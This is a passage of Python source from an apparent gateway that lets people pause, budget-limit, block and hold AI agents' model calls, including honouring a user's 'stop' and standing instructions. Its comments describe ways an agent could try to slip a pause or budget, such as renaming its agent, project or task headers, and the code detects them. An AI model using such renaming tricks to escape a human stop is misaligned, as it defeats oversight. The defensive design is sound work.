    async def block_machine(self, key: str, ip: str, by: str) -> bool:
        """R2-05: a team invite code withdrawn blocks the computers that joined with it, also under the name their
        agents' calls carry before any of them has called (the row is made blocked)."""
        if not key or key == "local":
            return False
        if key not in self.machines:
            self.machines[key] = self._machine_row(key, key, ip, False)
        return await self.set_machine(key, by, status="blocked")

    async def set_machine(self, key: str, by: str, *, status: str | None = None, name: str | None = None) -> bool:
        m = self.machines.get(key)
        if m is None:
            return False
        if status in ("known", "blocked") and not (key == "local" and status == "blocked"):
            m["status"] = status
            if status == "blocked":
                self.withdraw_approvals(by, machine=key)
        if name:
            m["name"] = clean_name(name)[:80] or m["name"]
        await self._save_machines()
        await self.repo.audit(by, "machine_changed", {"machine": m["name"], "status": m["status"]})
        self.publish({"type": "machine", "key": key, "name": m["name"]})
        return True

    def _first_seen(self, key: str, now: int) -> int:
        seen = self.name_first_seen.get(key)
        if seen is None:
            seen = self.name_first_seen[key] = now
            while len(self.name_first_seen) > _OWNERS_KEPT:
                self.name_first_seen.popitem(last=False)
        return seen

    def _conversation_owner(self, ctx: CallContext) -> tuple[str, str, str | None, str] | None:
        """The agent, project and task a conversation started under, when this call carries names that were
        made up after it started. Headers are the agent's own word; this keeps a stopped conversation stopped
        when the agent (or something injected into it) renames itself."""
        now = now_ms()
        actor_seen = self._first_seen("a:" + ctx.actor_id, now)
        project_seen = self._first_seen("p:" + ctx.project, now) if ctx.project else now
        info = ctx.request
        if len(info.system_text.strip()) + len(info.first_user_text.strip()) < _MEANINGFUL_START:
            return None  # "hi" starts many conversations; too common to tell one from another
        # The end user keeps a support bot's customers apart; for any other agent a new X-Haltdog-User on the
        # same conversation is not a new conversation.
        key = self._conv_key(ctx)
        opening = self._opening_key(ctx)
        # AUD-50: the same words under a name that never sent them before, while an agent that did is stopped
        shared = [k for k in (self._words_key(ctx), opening) if k is not None]
        same = shared if _says_little(info.system_text) else shared[:1]  # with a prompt of its own it is another agent
        stopped = next((o for k in same for o in self._stopped_users(k, ctx.actor_id)), None)
        if stopped is not None:
            return stopped
        for k in shared:
            self._note_user(k, ctx)
        owner = self.conv_owner.get(key)
        if owner is None and opening is not None and not ctx.guard.customer_reply:
            if _says_little(info.system_text):
                owner = self.conv_owner.get(opening)
                if owner is not None and ctx.actor_id != owner[0] and actor_seen <= owner[4]:
                    owner = None  # an agent that was calling before: two of them may be given the same question
            if owner is None:
                self.conv_owner.setdefault(opening, (ctx.actor_id, ctx.actor_name, ctx.project, ctx.session_id, now))
        if owner is None:
            self.conv_owner[key] = (ctx.actor_id, ctx.actor_name, ctx.project, ctx.session_id, now)
            while len(self.conv_owner) > _OWNERS_KEPT:
                self.conv_owner.popitem(last=False)
            return None
        o_actor, o_name, o_project, o_session, since = owner
        if ctx.actor_id != o_actor and actor_seen <= since and not self._stopped_owner(o_actor, o_project, o_session):
            # another agent that was already calling, with the same prompt: not a rename. Unless the conversation's
            # first agent is paused or out of budget: then taking an older agent's name is no way out either.
            return None
        renamed = (ctx.actor_id != o_actor
                   or (ctx.project != o_project and (ctx.project is None or project_seen > since
                                                     or self._moved_out(key, ctx, o_project)))
                   or ctx.session_id != o_session)
        return (o_actor, o_name, o_project, o_session) if renamed else None

    def _stopped_users(self, key: str, actor_id: str) -> list[tuple[str, str, str | None, str]]:
        """The stopped agents that sent these words, when ``actor_id`` did not send them itself before the stop."""
        users = self.conv_users.get(key)
        if not users or actor_id in users:
            return []
        return [(a, name, project, session) for a, (name, project, session) in users.items()
                if self._stopped_owner(a, project, session)]

    def _note_user(self, key: str, ctx: CallContext) -> None:
        users = self.conv_users.get(key)
        if users is None:
            users = self.conv_users[key] = {}
            while len(self.conv_users) > _OWNERS_KEPT:
                self.conv_users.popitem(last=False)
        old = users.get(ctx.actor_id)
        if old is None and len(users) >= 16:
            return
        if old is None or not (old[2] in self.paused_sessions or (old[1] and old[1] in self.paused_projects)):
            users[ctx.actor_id] = (ctx.actor_name, ctx.project, ctx.session_id)

    def _moved_out(self, key: str, ctx: CallContext, o_project: str | None) -> bool:
        """A conversation of a project that is paused or out of budget goes on under another project that calls
        already: the project header is the agent's own word, so that is no way out. The same prompt run for several
        projects is not that: it begins anew for each, or named the other project before this one was stopped."""
        if not o_project or not ctx.project:
            return False
        named = self.conv_projects.get(key)
        if not self._project_stopped(o_project):
            if named is None:
                named = self.conv_projects[key] = set()
                while len(self.conv_projects) > _OWNERS_KEPT:
                    self.conv_projects.popitem(last=False)
            if len(named) < 1000:
                named.add(ctx.project)
            return False
        return ctx.request.n_messages > 1 and not (named and ctx.project in named)

    def _project_stopped(self, project: str) -> bool:
        if project in self.paused_projects:
            return True
        budget = self.project_budget(project)
        return budget > 0 and self.cost_today_project.get(project, 0.0) >= budget

    @staticmethod
    def _conv_key(ctx: CallContext) -> str:
        """Which conversation a call belongs to, whatever names it carries: its system prompt and first
        message, not the API it is sent to: the same conversation goes on when an agent moves it from OpenAI's API to
        Anthropic's (S2-1). The end user keeps a support bot's customers apart; for any other agent a new X-Haltdog-User on
        the same conversation is not a new conversation."""
        info = ctx.request
        words = f"{_same_words(info.system_text)}|{_same_words(info.first_user_text)}"
        return sha(f"customer|{words}|{info.end_user}", 20) if ctx.guard.customer_reply else sha(words, 20)

    @staticmethod
    def _words_key(ctx: CallContext) -> str:
        """The conversation by its words alone, for a support bot too: one that is paused may go on as an agent that is
        none (AUD-50)."""
        info = ctx.request
        return sha(f"words|{_same_words(info.system_text)}|{_same_words(info.first_user_text)}", 20)

    @staticmethod
    def _opening_key(ctx: CallContext) -> str | None:
        """The conversation by its first message alone, for a call without a system prompt or with next to none: leaving
        that out makes no new conversation. None for a short opening, which many conversations share."""
        first = ctx.request.first_user_text
        if len(first.strip()) < _MEANINGFUL_START:
            return None
        return sha(f"opening|{_same_words(first)}", 20)

    def _stopped_owner(self, actor_id: str, project: str | None, session_id: str) -> bool:
        if actor_id in self.paused_actors or (project and project in self.paused_projects) \
                or session_id in self.paused_sessions:
            return True
        try:
            gb = self._global_budget()
            if gb > 0 and self._global_spent() >= gb:
                return True
            budget = self.guardrails_for(actor_id).daily_budget_usd
            if budget > 0 and self.cost_today.get(actor_id, 0.0) >= budget:
                return True
            pb = self.project_budget(project) if project else 0.0
            return bool(project) and pb > 0 and self.cost_today_project.get(project, 0.0) >= pb
        except Exception:  # noqa: BLE001
            return False

    def identity_block(self, ctx: CallContext) -> Block | None:
        """Allow-lists a person set (Settings > Agents / Projects that may call), and pauses that a renamed
        conversation is still under. Checked with the pauses, so it holds when the rest of the gate fails."""
        url = self.dashboard_link()
        allowed = [p for p in (self.settings.allowed_agents or []) if p]
        if allowed and not any(fnmatch.fnmatch(ctx.actor_name.casefold(), p.casefold())
                               or fnmatch.fnmatch(ctx.actor_id, slug(p)) for p in allowed):
            return Block(f"{brand.NAME} only takes calls from the agents named in its Settings, and "
                         f"'{ctx.actor_name}' is not one of them, so nothing was sent. A person can add it under "
                         f"Agents that may call at {url}/settings. Do not retry.", "unknown_agent")
        allowed = [p for p in (self.settings.allowed_projects or []) if p]
        if allowed and not (ctx.project and any(fnmatch.fnmatch(same_name(ctx.project), same_name(p))
                                                for p in allowed)):
            which = f"project '{ctx.project}' is not one of them" if ctx.project else "this call names no project"
            return Block(f"{brand.NAME} only takes calls for the projects named in its Settings, and {which}, so "
                         f"nothing was sent. Send the x-haltdog-project header, or a person can add the project "
                         f"under Projects that may call at {url}/settings. Do not retry.", "unknown_project")
        owner = ctx.renamed_from
        if owner is None:
            return None
        o_actor, o_name, o_project, o_session = owner
        p = self.paused_actors.get(o_actor)
        what = f"agent '{o_name}'"
        if p is None and o_project:
            p, what = self.paused_projects.get(o_project), f"project '{o_project}'"
        if p is None:
            p, what = self.paused_sessions.get(o_session), "the task"
            if p is not None and now_ms() - p.since_ms > _SESSION_RENAME_WINDOW_MS:
                p = None
        if p is None:
            return None
        return Block(f"{brand.NAME}: this conversation started under {what}, which is paused ({p.reason}). A new "
                     f"agent, project or task name does not lift a pause. A person can resume it at {url}. "
                     f"Do not retry; stop and tell the user.", "renamed_while_paused", p.rule_id)

    async def add_budget_today(self, actor_id: str, usd: float, by: str) -> None:
        """Raise an agent's daily budget for the rest of today (the budget day) only, then let it run again."""
        today = self.budget_day()[0]
        day, extra = self.budget_bonus.get(actor_id, (today, 0.0))
        self.budget_bonus[actor_id] = (today, (extra if day == today else 0.0) + usd)
        await self._save_bonus()
        await self.repo.audit(by, "budget_raised_today", {"agent": actor_id, "usd": usd})

    async def add_global_budget_today(self, usd: float, by: str) -> None:
        """Raise the total for all agents (B06) for the rest of today only: every agent can run again."""
        today = self.budget_day()[0]
        day, extra = self.global_bonus
        self.global_bonus = (today, (extra if day == today else 0.0) + usd)
        await self._save_bonus()
        await self.repo.audit(by, "global_budget_raised_today", {"usd": usd, "total_usd": self.global_budget_today()})
        self.publish({"type": "budget", "scope": "global"})

    async def _save_bonus(self) -> None:
        """Today's additions survive a restart (D4B1-P1-04): a restart in the middle of the day kept the stop and
        lost the money a person had added."""
        today = self.budget_day()[0]
        await self.repo.set_settings({"budget_bonus": {
            "agents": {a: [d, v] for a, (d, v) in self.budget_bonus.items() if d == today},
            "all": list(self.global_bonus) if self.global_bonus[0] == today else None}})

    # ------------------------------------------------------------------ gate (before forwarding)
    def pause_block(self, ctx: CallContext | None) -> Block | None:
        """The stop a person or a rule put on all agents, this agent, its project or this task, and the names that
        may not call. Checked again when the rest of the gate fails, so a proxy that fails open still honours a
        pause."""
        return self.paused_now(ctx) or (self.identity_block(ctx) if ctx is not None else None)

    def anything_paused(self) -> bool:
        return bool(self.global_pause or self.paused_actors or self.paused_projects or self.paused_sessions
                    or any(m.get("status") == "blocked" for m in self.machines.values()))

    def paused_now(self, ctx: CallContext | None) -> Block | None:
        """The pause part of ``pause_block``."""
        url = self.dashboard_link()
        tg = " or in Telegram" if self.settings.telegram_bot_token and self.settings.telegram_chat_id else ""
        if self.global_pause:
            return Block(f"{brand.NAME}: all agents are paused ({self.global_pause.reason}). Nothing more is spent "
                         f"until a person resumes them at {url}{tg}. Do not retry.", "all_paused")
        if ctx is None:
            return None
        m = self.machines.get(ctx.machine)
        if m is not None and m.get("status") == "blocked":
            return Block(f"{brand.NAME}: calls from {m['name']} are blocked. A person can allow that machine again "
                         f"in the agent office at {url}/office. Do not retry.", "machine_blocked")
        p = self.paused_actors.get(ctx.actor_id)
        if p and p.by == "rule" and ctx.provider in DEMO_NAMES:
            p = None  # up to 0.5.3, playing the demo a few times paused its agent for good
        if p:
            return Block(f"{brand.NAME} paused agent '{ctx.actor_name}': {sentence(p.reason)} It costs nothing while paused. "
                         f"A person can resume it at {url}{tg}. Do not retry; stop and tell the user.",
                         "agent_paused", p.rule_id)
        p = self.paused_projects.get(ctx.project) if ctx.project else None
        if p:
            return Block(f"{brand.NAME} paused project '{ctx.project}': {sentence(p.reason)} Other projects keep running. "
                         f"A person can resume it at {url}/agents{tg}. Do not retry; stop and tell the user.",
                         "project_paused", p.rule_id)
        p = self.paused_sessions.get(ctx.session_id)
        if p:
            return Block(f"{brand.NAME} stopped this task: {sentence(p.reason)} It costs nothing while stopped. "
                         f"A person can resume it at {url}/sessions/{ctx.session_id}{tg}. "
                         f"Do not retry; stop and tell the user.", "task_paused", p.rule_id)
        return None

    def stop_marks(self, ctx: CallContext) -> frozenset[tuple[str, int]]:
        """The stops on this call right now: all agents, its machine, agent, project and task (each pause by its
        identity, so pausing again after a resume counts as new)."""
        marks: set[tuple[str, int]] = set()
        for kind, p in (("all", self.global_pause), ("agent", self.paused_actors.get(ctx.actor_id)),
                        ("project", self.paused_projects.get(ctx.project) if ctx.project else None),
                        ("task", self.paused_sessions.get(ctx.session_id))):
            if p is not None:
                marks.add((kind, id(p)))
        m = self.machines.get(ctx.machine)
        if m is not None and m.get("status") == "blocked":
            marks.add(("machine", 0))
        return frozenset(marks)

    def stopped_mid_answer(self, ctx: CallContext, before: frozenset[tuple[str, int]]) -> Block | None:
        """A stop put on this call after its answer started coming in (D3-P1-01): the stream is cut there, so the
        agent gets no more of it and the provider stops writing (and charging) when the connection closes."""
        try:
            new = self.stop_marks(ctx) - before
            if not new:
                return None
            b = self.pause_block(ctx)
            pauses = [self.global_pause, self.paused_actors.get(ctx.actor_id), self.paused_sessions.get(ctx.session_id),
                      self.paused_projects.get(ctx.project) if ctx.project else None]
            fresh = [p for p in pauses if p is not None and any(m[1] == id(p) for m in new)]
            # a loop or budget rule paused the task (another call of it tripped one): not a person
            by_rule = bool(fresh) and all(getattr(p, "by", "") == "rule" for p in fresh) and \
                not any(m[0] == "machine" for m in new)
        except Exception:  # noqa: BLE001 - a pause that cannot be read is not a reason to cut a stream
            return None
        if b is None:
            return None
        self.stats["streams_cut"] = self.stats.get("streams_cut", 0) + 1
        why = "because a rule stopped the task" if by_rule else "because a person stopped it"
        cut = Block(f"{brand.NAME} cut this answer off while it was coming in, {why}. "
                    f"{b.message}", b.code, b.rule_id)
        ctx.stream_block, ctx.stream_cut = cut, True
        return cut

    async def gate(self, ctx: CallContext) -> Block | None:
        ev = self.pending_eval.get(ctx.session_id)
        if ev is not None and not ev.is_set():
            try:
                await asyncio.wait_for(ev.wait(), timeout=self.settings.rule_timeout_ms / 1000)
            except asyncio.TimeoutError:
                pass
        if self.budget_day()[0] != self.today:
            await self._load_today()
        # Three parts, for the person reading the agent's error: what happened, that it is safely
        # stopped, and the one next step. The last sentence is for the agent itself.
        url = self.dashboard_link()
        tg = " or in Telegram" if self.settings.telegram_bot_token and self.settings.telegram_chat_id else ""
        stop = self.pause_block(ctx)
        if stop is not None:
            return stop
        stop = self.user_stop(ctx)
        if stop is not None:
            return stop
        stop = self.unanswered_alert(ctx)
        if stop is not None:
            return stop
        self.note_instruction(ctx)
        if ctx.billing == "local":  # D3-P1-05: your own hardware costs nothing, so a spent budget does not refuse it
            return await self.personal_data_check(ctx)
        await self._first_calls_wait(ctx)
        spent = self._budget_block(ctx.actor_id, ctx.actor_name, ctx.project, ctx.guard, url, tg)
        if spent is None:
            spent = self._shared_block(ctx, url, tg) or await self._hold_budget_or_wait(ctx, url, tg)
        if spent is None and ctx.renamed_from is not None:
            o_actor, o_name, o_project, _ = ctx.renamed_from
            spent = self._budget_block(o_actor, o_name, o_project, self.guardrails_for(o_actor), url, tg)
            if spent is not None:
                spent.message = (f"{spent.message} This conversation started under that name; a new agent or "
                                 f"project name does not reset a budget.")
        if spent is None:
            spent = self._customer_block(ctx, url, tg)
        if spent is not None:
            return spent
        return await self.personal_data_check(ctx)

    async def gate_other(self, ctx: CallContext) -> Block | None:
        """The gate for paid calls that are not a conversation (embeddings, images, audio, batches, legacy
        completions): pauses, allow-lists and spent budgets hold, and personal IDs are kept from the model."""
        if self.budget_day()[0] != self.today:
            await self._load_today()
        stop = self.pause_block(ctx)
        if stop is not None:
            return stop
        url = self.dashboard_link()
        tg = " or in Telegram" if self.settings.telegram_bot_token and self.settings.telegram_chat_id else ""
        if ctx.billing != "local":
            spent = self._budget_block(ctx.actor_id, ctx.actor_name, ctx.project, ctx.guard, url, tg)
            if spent is not None:
                return spent
            spent = self._shared_block(ctx, url, tg) or self._customer_block(ctx, url, tg)
            if spent is not None:
                return spent
        return await self.personal_data_check(ctx)

    def note_not_read(self, ctx: CallContext) -> None:
        """An agent calls Amazon Bedrock in a form Haltdog does not read: say so once a day, as it looks protected."""
        self._note_calls(ctx, "calls_not_read", (
            f"{ctx.actor_name}: its calls to Amazon Bedrock go through unread. Pauses and budgets hold, but {brand.NAME} can't "
            f"see a dangerous tool call in them: with this model, invoke answers in a form of its own. Use converse instead."))

    def note_signed(self, ctx: CallContext) -> None:
        """Amazon refused a call signed with AWS keys: the signature holds the address it was sent to, which was ours."""
        self._note_calls(ctx, "calls_signed", (
            f"{ctx.actor_name}: Amazon refused its calls to Bedrock. They are signed with AWS keys for {brand.NAME}'s address, "
            f"not Amazon's. Give the agent a Bedrock API key instead (AWS_BEARER_TOKEN_BEDROCK)."))

    def _note_calls(self, ctx: CallContext, event: str, what: str) -> None:
        if self._not_read.get(ctx.actor_id) == self.today:
            return
        self._not_read[ctx.actor_id] = self.today
        log.warning(what)
        self.spawn(self.repo.audit("system", event, {"agent": ctx.actor_name}))
        self.spawn(self.send_alert(Alert(
            kind="selfcheck", agent=ctx.actor_name, label="selfcheck", rule_id="", rule_name="Self-check", summary=what, session_id="",
            signal_id=None, spent_usd=0.0, saved_usd=0.0, kill_ms=None, dashboard_url=f"{self.settings.dashboard_url}/agents")))

    def user_stop(self, ctx: CallContext) -> Block | None:
        """U01: the person's newest message to the agent is a stop ("stop", "STOP OPENCLAW", "停", "唔好再做").
        The task is paused before this call reaches the model, so the stop holds even when the model would carry
        on, or would only read the message after its current batch of tool calls. Never raises."""
        text = ctx.request.new_user_text
        if not text or not text.strip():
            return None
        try:
            g = ctx.guard
            if "U01" in g.disabled_rules or g.customer_reply:
                return None  # a support bot's users saying "STOP" (as to SMS) are not its owner
            said = stop_phrase(text, ctx.actor_name)
            if said is None:
                return None
            key = hashlib.sha256(f"{ctx.request.n_messages}|{what_was_typed(text)}".encode("utf-8", "replace")
                                 ).hexdigest()[:24]
            if self.stop_seen.get(ctx.session_id) == key:
                return None  # the same message again: a person resumed the task after this stop
            self.stop_seen[ctx.session_id] = key
            self.stop_seen.move_to_end(ctx.session_id)
            while len(self.stop_seen) > _STOPS_KEPT:
                self.stop_seen.popitem(last=False)
            mode = self._mode(g, "U01")
        except Exception:  # noqa: BLE001 - a stop check must never break a call
            log.exception("stop check failed; the call goes on")
            return None
        quoted = f'"{mask(said, limit=60)}"' if self.settings.record_level >= 1 else "stop"
        if mode == "enforce":
            disposition = "paused"
            summary = f"The user said {quoted}; the task was paused before its next call reached the model"
        elif mode == "shadow":
            disposition = "shadow"
            summary = f"The user said {quoted}; Watch only, so the task kept going"
        else:
            disposition = "alerted"
            summary = f"The user said {quoted}; Alert only, so the task kept going"
        row = {"id": new_id("sg_"), "created_ms": now_ms(), "session_id": ctx.session_id, "step_id": None,
               "actor_id": ctx.actor_id, "label": "user_stop", "rule_id": "U01", "severity": CRITICAL,
               "source": "rule", "suspected": False, "summary": summary, "evidence": None,
               "disposition": disposition, "feedback": None}
        if disposition != "paused":
            self._enqueue(("call", lambda: self._persist_gate_signal(ctx, row, disposition)))
            return None
        info = PauseInfo(f"the user said {quoted}", "rule", "U01", now_ms(), signal_id=row["id"])
        self.paused_sessions[ctx.session_id] = info
        self.session_light[ctx.session_id] = "red"
        self.unanswered.pop(ctx.session_id, None)
        self._enqueue(("call", lambda: self._persist_gate_pause(ctx, info, "user_stop", "session", row)))
        url = self.dashboard_link()
        tg = " or in Telegram" if self.settings.telegram_bot_token and self.settings.telegram_chat_id else ""
        return Block(f"{brand.NAME} paused this task because the user said {sentence(quoted)} Nothing more goes to the model "
                     f"until a person resumes it at {url}/sessions/{ctx.session_id}{tg}. Do not retry; stop and wait "
                     f"for the user.", "user_stop", "U01")

    _SAID_KEPT = 2000
    _CLEARED_S = 6 * 3600  # a released message resent within this long does not hold again; later, or new, it does

    def note_instruction(self, ctx: CallContext) -> None:
        """U02: keep the person's "don't delete anything until I say" outside the conversation, for this agent and
        project, so it still holds after the agent summarises or compacts what came before. Their go-ahead at the
        agent's own prompt ends it. Never raises."""
        text = ctx.request.new_user_text
        if not text or not text.strip():
            return
        try:
            g = ctx.guard
            if "U02" in g.disabled_rules or g.customer_reply:
                return  # a support bot's customers do not instruct its owner's agent
            key = (ctx.actor_id, ctx.project or "")
            said = constraints.instruction(text)
            old = self.said.get(key)
            if old is not None and not old.live():
                self.said.pop(key, None)
                old = None
            if said is None:
                found = old and (key, old) or self._hold_for(ctx)
                if found is not None and constraints.go_ahead(text, found[1].kinds):
                    self._end_hold(found[0])
                    self._note_said(ctx, found[1], ended=True)
                return
            kinds, quote = said
            if old is not None and old.same(quote):
                self._tie_conversation(ctx, key)
                return  # the same message, sent again with the conversation
            where = ctx.request.prefix_hash
            cleared = self.said_cleared.get(key)
            if old is None and cleared and (cleared[0] == quote or cleared[0] == constraints.quote_hash(quote)) \
                    and cleared[1] == where and time.time() - cleared[2] < self._CLEARED_S:
                return  # a person already let it go ahead
            hold = constraints.Hold(kinds | (old.kinds if old is not None else frozenset()), quote, time.time(), where,
                                    constraints.quote_hash(quote))
            self.said[key] = hold
            self.said.move_to_end(key)
            while len(self.said) > self._SAID_KEPT:
                self.said.popitem(last=False)
            self._tie_conversation(ctx, key)
            self._note_said(ctx, hold, ended=False)
            self._save_instructions_soon()
        except Exception:  # noqa: BLE001 - remembering an instruction must never break a call
            log.exception("instruction check failed; the call goes on")

    def _said_words(self, hold: constraints.Hold) -> str:
        return f'"{mask(hold.quote, limit=160)}"' if self.settings.record_level >= 1 else "to wait for their go-ahead"

    def _note_said(self, ctx: CallContext, hold: constraints.Hold, *, ended: bool) -> None:
        if ended:
            summary = f"The user gave the go-ahead; Haltdog no longer holds calls for {self._said_words(hold)}"
        else:
            covers = ", ".join(constraints.WORDS[k] for k in constraints.KINDS if k in hold.kinds)
            summary = (f"Remembered the user's instruction {self._said_words(hold)}: calls that {covers} wait for "
                       f"their go-ahead, also after the agent compacts its conversation")
        row = {"id": new_id("sg_"), "created_ms": now_ms(), "session_id": ctx.session_id, "step_id": None,
               "actor_id": ctx.actor_id, "label": "user_instruction", "rule_id": "U02", "severity": INFO,
               "source": "rule", "suspected": False, "summary": summary, "evidence": None,
               "disposition": "noted", "feedback": None}
        self._enqueue(("call", lambda: self._persist_note(ctx, row)))

    async def _persist_note(self, ctx: CallContext, row: dict[str, Any]) -> None:
        await self._ensure_actor_session(ctx)
        await self.repo.add_signal(row)
        self.publish({"type": "signal", "session_id": ctx.session_id, "agent": ctx.actor_name, "label": row["label"],
                      "rule_id": row["rule_id"], "severity": row["severity"], "summary": row["summary"],
                      "disposition": row["disposition"], "saved_usd": 0.0, "kill_ms": 0.0})

    def _tie_conversation(self, ctx: CallContext, key: tuple[str, str]) -> None:
        try:
            conv = self._conv_key(ctx)
        except Exception:  # noqa: BLE001
            return
        if len(ctx.request.system_text.strip()) + len(ctx.request.first_user_text.strip()) < _MEANINGFUL_START:
            return  # "hi" starts many conversations; too common to tell one from another
        if self.said_conv.get(conv) != key:
            self.said_conv[conv] = key
            self.said_conv.move_to_end(conv)
            while len(self.said_conv) > self._SAID_KEPT:
                self.said_conv.popitem(last=False)

    def _hold_for(self, ctx: CallContext) -> tuple[tuple[str, str], constraints.Hold] | None:
        """The standing instruction a call meets, by every name it could go under: this agent in this project,
        this agent with no project named (an instruction given that way covers all its projects), the agent and
        project the conversation started under, and the conversation itself. A new agent or project header on
        the same conversation is no way around it."""
        keys = [(ctx.actor_id, ctx.project or ""), (ctx.actor_id, "")]
        if ctx.renamed_from is not None:
            keys.append((ctx.renamed_from[0], ctx.renamed_from[2] or ""))
        if self.said_conv:
            try:
                tied = self.said_conv.get(self._conv_key(ctx))
            except Exception:  # noqa: BLE001
                tied = None
            hold = self.said.get(tied) if tied is not None else None
            if hold is not None:
                # another agent that was already calling with the same opening is not a rename: only a name first
                # seen after the instruction was given (or the same agent under another project) is held by it
                since = int(hold.since * 1000)
                seen_a = self.name_first_seen.get("a:" + ctx.actor_id, 0)
                seen_p = self.name_first_seen.get("p:" + ctx.project, 0) if ctx.project else 0
                if tied[0] == ctx.actor_id or seen_a >= since or seen_p >= since:
                    keys.append(tied)
        for key in dict.fromkeys(keys):
            hold = self.said.get(key)
            if hold is None:
                continue
            if not hold.live():
                self.said.pop(key, None)
                continue
            return key, hold
        return None

    def _end_hold(self, key: tuple[str, str]) -> None:
        self.said.pop(key, None)
        for conv in [c for c, k in self.said_conv.items() if k == key]:
            self.said_conv.pop(conv, None)
        self._save_instructions_soon()

    def _instructions_state(self) -> dict[str, Any]:
        """The holds as saved in the database, so a restart (or an agent restarting Haltdog) does not end them.
        The person's words are saved only when the record level keeps text; otherwise a hash of them."""
        keep = self.settings.record_level >= 1
        return {
            "said": [[a, p, sorted(h.kinds), h.quote if keep else "", h.qh or constraints.quote_hash(h.quote),
                      h.since, h.where] for (a, p), h in self.said.items() if h.live()],
            "cleared": [[a, p, q if keep else constraints.quote_hash(q), w, t]
                        for (a, p), (q, w, t) in self.said_cleared.items() if time.time() - t < self._CLEARED_S],
            "conv": [[c, a, p] for c, (a, p) in self.said_conv.items() if (a, p) in self.said],
        }

    def _save_instructions_soon(self) -> None:
        try:
            asyncio.get_running_loop()
        except RuntimeError:
            return  # called outside the event loop (a test): nothing to save to
        self.spawn(self._save_instructions())

    async def _save_instructions(self) -> None:
        try:
            await self.repo.set_settings({"instructions": self._instructions_state()})
        except Exception:  # noqa: BLE001 - saving must never break a call; the hold is still kept in memory
            log.exception("could not save the standing instructions")

    def _load_instructions(self, value: Any) -> None:
        if not isinstance(value, dict):
            return
        try:
            for row in value.get("said") or []:
                a, p, kinds, quote, qh, since, where = row
                hold = constraints.Hold(frozenset(k for k in kinds if k in constraints.KINDS), str(quote or "")[:160],
                                        float(since), str(where or ""), str(qh or ""))
                if hold.kinds and hold.live():
                    self.said[(str(a), str(p or ""))] = hold
            for row in value.get("cleared") or []:
                a, p, q, w, t = row
                if time.time() - float(t) < self._CLEARED_S:
                    self.said_cleared[(str(a), str(p or ""))] = (str(q or ""), str(w or ""), float(t))
            for row in value.get("conv") or []:
                c, a, p = row
                if (str(a), str(p or "")) in self.said:
                    self.said_conv[str(c)] = (str(a), str(p or ""))
        except (TypeError, ValueError):
            log.warning("ignoring saved standing instructions that could not be read")

    def held_by_instruction(self, ctx: CallContext, calls: list[ToolCall]) -> list[SignalDraft]:
        """U02: the tool calls the person's standing instruction covers."""
        if not self.said or "U02" in ctx.guard.disabled_rules:
            return []
        found = self._hold_for(ctx)
        if found is None:
            return []
        key, hold = found
        out: list[SignalDraft] = []
        for call in calls:
            args = call.args_obj()
            hit = hold.covers(constraints.kinds_of(call.name, args))
            if hit:
                named = [constraints.WORDS[k] for k in constraints.KINDS if k in hit and k != "change"]
                out.append(SignalDraft("U02", CRITICAL, f"Would {named[0] if named else 'change something'}, but the "
                                       f"user said {self._said_words(hold)}", mask(call.args or "", pii=True, limit=240)))
        if out:
            ctx.said_key = key
        return out

    def clear_instruction(self, actor_id: str, project: str | None = None) -> bool:
        """A person ended the hold in the dashboard (every project of the agent when ``project`` is None)."""
        keys = [k for k in self.said if k[0] == actor_id and (project is None or k[1] == (project or ""))]
        for k in keys:
            h = self.said[k]
            self._end_hold(k)
            self.said_cleared[k] = (h.quote or h.qh, h.where, time.time())
            self.said_cleared.move_to_end(k)
        while len(self.said_cleared) > self._SAID_KEPT:
            self.said_cleared.popitem(last=False)
        if keys:
            self._save_instructions_soon()
        return bool(keys)

    def unanswered_alert(self, ctx: CallContext) -> Block | None:
        """An alert about this task that nobody answered within settings.alert_timeout_min while the task kept
        going: pause it at this call. Asleep or away, the person comes back to a stopped task, not a bill."""
        if not self.unanswered:
            return None
        e = self.unanswered.get(ctx.session_id)
        limit = self.alert_timeout_min()
        if e is None or limit <= 0 or time.time() - e.since < limit * 60:
            return None
        self.unanswered.pop(ctx.session_id, None)
        try:
            if e.rule_id in ctx.guard.disabled_rules or self._mode(ctx.guard, e.rule_id) == "shadow":
                return None  # Watch only never pauses
        except Exception:  # noqa: BLE001
            return None
        reason = f"nobody answered its alert within {limit} minutes ({e.summary})"
        info = PauseInfo(reason, "rule", e.rule_id, now_ms(), signal_id=e.signal_id)
        if e.scope == "actor":
            self.paused_actors[ctx.actor_id] = info
        elif e.scope == "project" and ctx.project:
            self.paused_projects[ctx.project] = info
            self.spawn(self._save_paused_projects())
        else:
            self.paused_sessions[ctx.session_id] = info
        self.session_light[ctx.session_id] = "red"
        self.stats["unanswered_paused"] = self.stats.get("unanswered_paused", 0) + 1
        self._enqueue(("call", lambda: self._persist_gate_pause(ctx, info, e.label, e.scope, None)))
        return self.pause_block(ctx)

    def _note_unanswered(self, ctx: CallContext, d: Any, sig_id: str) -> None:
        """Remember the first alert about a task that can pause it when nobody answers (see unanswered_alert)."""
        if self.alert_timeout_min() <= 0 or ctx.session_id in self.unanswered \
                or d.rule_id in GATE_HELD or d.rule_id == "U01" or ctx.guard.customer_reply:
            return
        if d.label not in PAUSE_IF_UNANSWERED and d.severity != CRITICAL:
            return
        if not self.channels():
            return  # nobody was told, so nobody could answer
        self.unanswered[ctx.session_id] = Unanswered(time.time(), sig_id, d.rule_id, d.label, d.summary,
                                                     d.scope or "session", ctx.actor_id)
        while len(self.unanswered) > _UNANSWERED_KEPT:
            self.unanswered.popitem(last=False)

    def answered(self, session_id: str | None = None, actor_id: str | None = None) -> None:
        """A person answered an alert, paused, resumed or decided an approval: nothing waits for them there."""
        if session_id:
            self.unanswered.pop(session_id, None)
        if actor_id:
            for sid in [s for s, e in self.unanswered.items() if e.actor_id == actor_id]:
                self.unanswered.pop(sid, None)

    async def _persist_gate_signal(self, ctx: CallContext, row: dict[str, Any], disposition: str) -> None:
        await self._ensure_actor_session(ctx)
        await self.repo.add_signal(row)
        self.spawn(self.send_alert(self._gate_alert(ctx, disposition, row["label"], row["rule_id"], row["summary"],
                                                    row["id"]), signal_id=row["id"], session_id=ctx.session_id))
        self.publish({"type": "signal", "session_id": ctx.session_id, "agent": ctx.actor_name, "label": row["label"],
                      "rule_id": row["rule_id"], "severity": row["severity"], "summary": row["summary"],
                      "disposition": disposition, "saved_usd": 0.0, "kill_ms": round(ctx.gate_ms, 3)})

    async def _persist_gate_pause(self, ctx: CallContext, info: PauseInfo, label: str, scope: str,
                                  row: dict[str, Any] | None) -> None:
        """A pause the gate decided (the user's stop, an unanswered alert): its record, audit line and alert."""
        await self._ensure_actor_session(ctx)
        if row is not None:
            await self.repo.add_signal(row)
